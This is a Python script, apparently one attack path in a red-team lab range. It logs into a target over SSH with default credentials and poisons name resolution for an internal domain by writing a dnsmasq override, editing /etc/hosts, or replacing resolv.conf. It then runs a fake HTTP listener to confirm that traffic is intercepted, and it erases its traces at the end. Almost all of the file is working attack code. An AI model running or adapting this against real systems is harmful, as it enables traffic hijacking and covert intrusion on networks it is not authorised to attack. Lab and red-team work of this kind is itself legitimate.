"""Path N3 — DNS Cache Poisoning.

ubuntu-arena 에서 로컬 DNS 설정을 변조하여
내부 서비스(internal-api.arena.local)의 트래픽을 공격자 IP 로 리다이렉트한다.
"""

import os
import time

import paramiko

from lib.event_bus import publish

CAMPAIGN = os.environ.get("CAMPAIGN_ID", "unknown")
ROUND = int(os.environ.get("ROUND_NUM", "0"))
MODE = os.environ.get("ATTEMPT_MODE", "attack")
TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
ATTACKER_IP = os.environ.get("ATTACKER_IP", "10.66.10.10")

HIJACK_DOMAIN = "internal-api.arena.local"
LEGIT_IP = "10.66.10.20"


def main() -> None:
    ctx = {"campaign": CAMPAIGN, "round": ROUND, "mode": MODE, "path": "N3"}
    publish("red.attempt.started", {**ctx, "target": TARGET, "technique": "dns_poisoning"})

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(TARGET, username="deploy", password="deploy", timeout=10)
    except Exception as e:
        print(f"[N3] SSH failed: {e}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "ssh_failed"})
        return

    publish("red.foothold", {**ctx, "access": "ssh", "user": "deploy"})

    # 1. dnsmasq 설정 디렉토리 쓰기 가능 여부 확인
    _, stdout, _ = ssh.exec_command("test -w /etc/dnsmasq.d && echo writable || echo denied")
    dnsmasq_access = stdout.read().decode().strip()
    print(f"[N3] dnsmasq.d access: {dnsmasq_access}")

    poisoned = False

    if dnsmasq_access == "writable":
        # 2a. dnsmasq 오버라이드 파일로 DNS 레코드 주입
        poison_cmd = (
            f"echo 'address=/{HIJACK_DOMAIN}/{ATTACKER_IP}' "
            f"> /etc/dnsmasq.d/poison.conf && "
            f"sudo systemctl restart dnsmasq 2>/dev/null || "
            f"sudo killall -HUP dnsmasq 2>/dev/null || true"
        )
        _, stdout, stderr = ssh.exec_command(poison_cmd)
        out = stdout.read().decode().strip()
        err = stderr.read().decode().strip()
        print(f"[N3] dnsmasq poison: {out} {err}")

        time.sleep(1)

        # 검증: DNS 조회
        _, stdout, _ = ssh.exec_command(
            f"getent hosts {HIJACK_DOMAIN} 2>/dev/null || "
            f"python3 -c \"import socket; print(socket.gethostbyname('{HIJACK_DOMAIN}'))\" 2>/dev/null"
        )
        resolved = stdout.read().decode().strip()
        print(f"[N3] {HIJACK_DOMAIN} resolves to: {resolved}")

        if ATTACKER_IP in resolved:
            poisoned = True
            print("[N3] DNS poisoning via dnsmasq succeeded")
    else:
        print("[N3] dnsmasq.d not writable, trying /etc/hosts fallback")

    if not poisoned:
        # 2b. /etc/hosts 직접 변조 시도
        hosts_cmd = (
            f"echo '{ATTACKER_IP} {HIJACK_DOMAIN}' >> /etc/hosts 2>/dev/null && echo ok || echo denied"
        )
        _, stdout, _ = ssh.exec_command(hosts_cmd)
        hosts_result = stdout.read().decode().strip()
        print(f"[N3] /etc/hosts write: {hosts_result}")

        if hosts_result == "ok":
            # 검증
            _, stdout, _ = ssh.exec_command(
                f"getent hosts {HIJACK_DOMAIN} 2>/dev/null || "
                f"python3 -c \"import socket; print(socket.gethostbyname('{HIJACK_DOMAIN}'))\" 2>/dev/null"
            )
            resolved = stdout.read().decode().strip()
            print(f"[N3] {HIJACK_DOMAIN} resolves to: {resolved}")

            if ATTACKER_IP in resolved:
                poisoned = True
                print("[N3] DNS poisoning via /etc/hosts succeeded")

    if not poisoned:
        # 2c. resolv.conf 변조 — 로그 DNS 서버 변경 시도
        resolv_cmd = (
            f"cp /etc/resolv.conf /etc/resolv.conf.bak 2>/dev/null; "
            f"echo 'nameserver {ATTACKER_IP}' > /etc/resolv.conf 2>/dev/null && echo ok || echo denied"
        )
        _, stdout, _ = ssh.exec_command(resolv_cmd)
        resolv_result = stdout.read().decode().strip()
        print(f"[N3] resolv.conf write: {resolv_result}")

        if resolv_result == "ok":
            poisoned = True
            print("[N3] DNS poisoning via resolv.conf redirect succeeded")

    # 3. DNS 의존 트래픽 가로채기 시뮬레이션
    intercepted = False
    if poisoned:
        # 가짜 HTTP 서버 시작 (공격자 IP 로 오는 요청 수신)
        listener_cmd = (
            "timeout 5 python3 -c \""
            "import http.server,json;"
            "class H(http.server.BaseHTTPRequestHandler):"
            " def do_GET(self):"
            "  self.send_response(200);"
            "  self.end_headers();"
            "  self.wfile.write(json.dumps({'hijacked':True}).encode());"
            "  print('INTERCEPTED');"
            " def log_message(self,*a):pass;"
            "http.server.HTTPServer(('0.0.0.0',9090),H).serve_forever()"
            "\" 2>/dev/null &"
        )
        ssh.exec_command(listener_cmd)
        time.sleep(1)

        # DNS 이름으로 요청 보내서 가로채기 확인
        _, stdout, _ = ssh.exec_command(
            f"curl -s --connect-timeout 3 http://{HIJACK_DOMAIN}:9090/ 2>/dev/null || echo fail"
        )
        curl_result = stdout.read().decode().strip()
        print(f"[N3] Intercept test: {curl_result}")
        intercepted = "hijacked" in curl_result

    # 4. 흔적 정리
    ssh.exec_command("rm -f /etc/dnsmasq.d/poison.conf 2>/dev/null")
    ssh.exec_command(
        f"sed -i '/{ATTACKER_IP}.*{HIJACK_DOMAIN}/d' /etc/hosts 2>/dev/null"
    )
    ssh.exec_command(
        "[ -f /etc/resolv.conf.bak ] && cp /etc/resolv.conf.bak /etc/resolv.conf 2>/dev/null"
    )
    ssh.exec_command("sudo killall -HUP dnsmasq 2>/dev/null || true")

    ssh.close()

    if poisoned and intercepted:
        publish("red.objective", {
            **ctx,
            "objective": "dns_hijack_traffic_intercepted",
            "domain": HIJACK_DOMAIN,
            "redirected_to": ATTACKER_IP,
            "technique": "dns_cache_poisoning",
        })
        publish("red.done", {**ctx, "verdict": "BREACH",
                             "detail": f"DNS hijack: {HIJACK_DOMAIN} → {ATTACKER_IP}, traffic intercepted"})
    elif poisoned:
        publish("red.objective", {
            **ctx,
            "objective": "dns_records_poisoned",
            "domain": HIJACK_DOMAIN,
            "technique": "dns_cache_poisoning",
        })
        publish("red.done", {**ctx, "verdict": "BREACH+DETECTED",
                             "detail": f"DNS poisoned but traffic intercept failed"})
    else:
        publish("red.done", {**ctx, "verdict": "BLOCKED",
                             "reason": "dns_config_write_denied"})


if __name__ == "__main__":
    main()
